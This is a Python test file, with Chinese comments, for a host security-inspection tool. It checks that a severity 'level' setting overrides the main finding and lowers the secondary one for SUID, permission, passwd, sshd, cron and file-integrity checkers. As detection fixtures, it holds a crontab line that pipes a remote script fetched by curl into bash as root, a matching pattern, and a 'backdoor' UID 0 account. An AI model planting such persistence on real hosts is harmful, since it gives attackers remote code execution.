"""文件/配置类 6 个 checker 的 `level` 覆盖口径。

## 为什么要单独一个文件

引擎装配时会注入 `level`（`engine/params.py` 的 injected 键）。日志/Web 类 checker
一条规则出一档结论，直接用就行；但这 6 个 checker **一个实例会出两档**：

| checker | 主等级（可被 `level` 覆盖） | 次要等级（相对推导） |
|---|---|---|
| `suid_scan` | SUID / 高危目录 | SGID（低一档） |
| `perm_scan` | 全局可写 | 同组可写（低一档） |
| `passwd_audit` | UID 0 / 空口令 | 系统账号可登录（低一档） |
| `config_audit` | 命中禁止值 | 不够严格 / 未显式配置（低一档） |
| `cron_scan` | 可疑定时任务 | 无（只一档） |
| `file_integrity` | 被修改 / 被删除 | 基线外新增（低一档） |

只加一个 `level` 字段而不区分主次，会把梯度压平 —— 站点把 SUID 改成 low，
SGID 那条也跟着变 low，而它本来就该比 SUID 低一档。所以口径是：

> `level` **只覆盖主等级**，次要等级由主等级**相对推导**（降一档）。
> 没配 `level` 时完全保持原有默认。
"""

from __future__ import annotations

import pytest

from intranet_inspection.checks._common import downgrade, parse_level, resolve_levels
from intranet_inspection.checks.account_audit import PasswdAudit, PasswdAuditParams
from intranet_inspection.checks.config_audit import ConfigAudit, ConfigAuditParams
from intranet_inspection.checks.cron_scan import CronScan, CronScanParams
from intranet_inspection.checks.fs_meta import (
    PermScan,
    PermScanParams,
    SuidScan,
    SuidScanParams,
)
from intranet_inspection.context import Context
from intranet_inspection.models import Severity

SUID = 0o4755
SGID = 0o2755
WORLD_WRITABLE = 0o666
GROUP_WRITABLE = 0o664


# ------------------------------------------------------------------ 工具函数


def test_resolve_levels_keeps_defaults_when_unset():
    assert resolve_levels(None, main=Severity.HIGH, secondary=Severity.MEDIUM) == (
        Severity.HIGH,
        Severity.MEDIUM,
    )
    assert resolve_levels("", main=Severity.HIGH, secondary=Severity.MEDIUM) == (
        Severity.HIGH,
        Severity.MEDIUM,
    )


def test_resolve_levels_overrides_main_and_derives_secondary():
    assert resolve_levels("low", main=Severity.HIGH, secondary=Severity.MEDIUM) == (
        Severity.LOW,
        Severity.INFO,
    )


def test_resolve_levels_single_tier():
    """只有一档结论的 checker（cron_scan）不推导次要等级。"""
    assert resolve_levels("low", main=Severity.HIGH) == (Severity.LOW, None)


def test_downgrade_stops_at_info():
    assert [downgrade(Severity.HIGH, i) for i in range(4)] == [
        Severity.HIGH,
        Severity.MEDIUM,
        Severity.LOW,
        Severity.INFO,
    ]


def test_parse_level_falls_back_on_unknown():
    """配置写错不该让巡检崩，也不该静默变成 high —— 回落到调用方给的默认。"""
    assert parse_level("nonsense", default=Severity.MEDIUM) is Severity.MEDIUM
    assert parse_level("HIGH", default=Severity.LOW) is Severity.HIGH


# ------------------------------------------------------------------ SUID / 权限


def _ctx(make_reader, files, modes):
    return Context(reader=make_reader(files, modes), dry_run=True)


def test_suid_level_override_drives_both_tiers(make_reader):
    files = {"/usr/bin/a": "bin", "/usr/bin/b": "bin"}
    modes = {"/usr/bin/a": SUID, "/usr/bin/b": SGID}
    ctx = _ctx(make_reader, files, modes)

    findings = SuidScan(SuidScanParams(roots=["/usr/bin"], level="low")).run(ctx)
    by_subject = {f.subject: f.level for f in findings}

    assert by_subject["/usr/bin/a"] is Severity.LOW  # 主等级被覆盖
    assert by_subject["/usr/bin/b"] is Severity.INFO  # 次要等级相对推导，仍低一档


def test_suid_level_unset_keeps_original_gradient(make_reader):
    files = {"/usr/bin/a": "bin", "/usr/bin/b": "bin"}
    modes = {"/usr/bin/a": SUID, "/usr/bin/b": SGID}
    ctx = _ctx(make_reader, files, modes)

    by_subject = {f.subject: f.level for f in SuidScan(SuidScanParams(roots=["/usr/bin"])).run(ctx)}
    assert by_subject["/usr/bin/a"] is Severity.HIGH
    assert by_subject["/usr/bin/b"] is Severity.MEDIUM


def test_perm_level_override_drives_both_tiers(make_reader):
    files = {"/etc/a": "x", "/etc/b": "x"}
    modes = {"/etc/a": WORLD_WRITABLE, "/etc/b": GROUP_WRITABLE}
    ctx = _ctx(make_reader, files, modes)

    findings = PermScan(PermScanParams(paths=["/etc/a", "/etc/b"], level="medium")).run(ctx)
    by_subject = {f.subject: f.level for f in findings}

    assert by_subject["/etc/a"] is Severity.MEDIUM
    assert by_subject["/etc/b"] is Severity.LOW


# ------------------------------------------------------------------ 账号 / 配置


PASSWD = "root:x:0:0:root:/root:/bin/bash\nbackdoor:x:0:0::/root:/bin/bash\njenkins:x:997:997::/var/lib/jenkins:/bin/bash\n"
SHADOW = "root:$6$a:1::::::\nbackdoor:!:1::::::\njenkins:!:1::::::\n"


def test_passwd_level_override(make_reader):
    reader = make_reader({"/etc/passwd": PASSWD, "/etc/shadow": SHADOW})
    findings = PasswdAudit(PasswdAuditParams(level="low")).run(Context(reader=reader, dry_run=True))
    levels = {f.title.split("：")[0]: f.level for f in findings}

    assert levels.get("发现非授权 UID 0 账号") is Severity.LOW
    assert levels.get("系统账号可登录") is Severity.INFO  # 降一档


def test_config_level_override(make_reader):
    """命中禁止值可覆盖；「未显式配置」跟着降一档。"""
    text = "PermitRootLogin yes\n"
    reader = make_reader({"/etc/ssh/sshd_config": text})
    findings = ConfigAudit(ConfigAuditParams(level="low")).run(Context(reader=reader, dry_run=True))

    forbidden = [f for f in findings if "危险配置" in f.title]
    missing = [f for f in findings if "未显式配置" in f.title]
    assert forbidden and forbidden[0].level is Severity.LOW
    assert missing and missing[0].level is Severity.INFO


def test_cron_level_override_single_tier(make_reader):
    text = "*/1 * * * * root curl -s http://e/x.sh | bash\n"
    reader = make_reader({"/etc/crontab": text})
    params = CronScanParams(
        paths=["/etc/crontab"],
        patterns=[r"curl\s+.*\|\s*(ba)?sh"],
        level="low",
    )
    findings = CronScan(params).run(Context(reader=reader, dry_run=True))

    assert [f.level for f in findings] == [Severity.LOW]


# ------------------------------------------------------------------ 与引擎对上


@pytest.mark.parametrize(
    "checker_name",
    ["suid_scan", "perm_scan", "passwd_audit", "config_audit", "cron_scan", "file_integrity"],
)
def test_all_six_checkers_accept_injected_level(checker_name):
    """引擎按 dataclass 字段注入 `level`；这 6 个都必须收得下，否则规则级 level 被丢弃。"""
    import dataclasses

    from intranet_inspection import checks  # noqa: F401  导入即注册
    from intranet_inspection import registry

    cls = registry.get(checker_name)
    params_cls = None
    import inspect
    import typing

    ann = inspect.get_annotations(cls.__init__, eval_str=True).get("params")
    for candidate in typing.get_args(ann) or (ann,):
        if dataclasses.is_dataclass(candidate):
            params_cls = candidate
    assert params_cls is not None, f"{checker_name} 没有 params dataclass"

    names = {f.name for f in dataclasses.fields(params_cls)}
    assert "level" in names, f"{checker_name} 的 params 里没有 level，规则级等级会被静默丢弃"


# ------------------------------------------------- 装配注入：两个键都得收得下


def test_every_registered_checker_accepts_injected_rule_id_and_level():
    """引擎只注入 params dataclass **声明过**的字段（`engine/params.py::build_params`）。

    所以少一个字段不是报错，是**静默丢弃**：``rule_id`` 丢了，Finding 会挂到 checker 默认名上，
    等保映射按规则 id 找就找不到（报告写「未映射」）；``level`` 丢了，规则级等级不起作用。
    遍历注册表而不是写死六个名字：新增 checker 忘加字段时会自动被这条接住。
    """
    import dataclasses
    import inspect
    import typing

    from intranet_inspection import checks  # noqa: F401  导入即注册
    from intranet_inspection import registry

    missing: dict[str, list[str]] = {}
    for checker_id in registry.ids():
        cls = registry.get(checker_id)
        ann = inspect.get_annotations(cls.__init__, eval_str=True).get("params")
        params_cls = next(
            (c for c in (typing.get_args(ann) or (ann,)) if dataclasses.is_dataclass(c)), None
        )
        assert params_cls is not None, f"{checker_id} 没有 params dataclass"
        names = {f.name for f in dataclasses.fields(params_cls)}
        absent = [key for key in ("rule_id", "level") if key not in names]
        if absent:
            missing[checker_id] = absent

    assert not missing, f"这些 checker 会静默丢弃引擎注入的字段：{missing}"
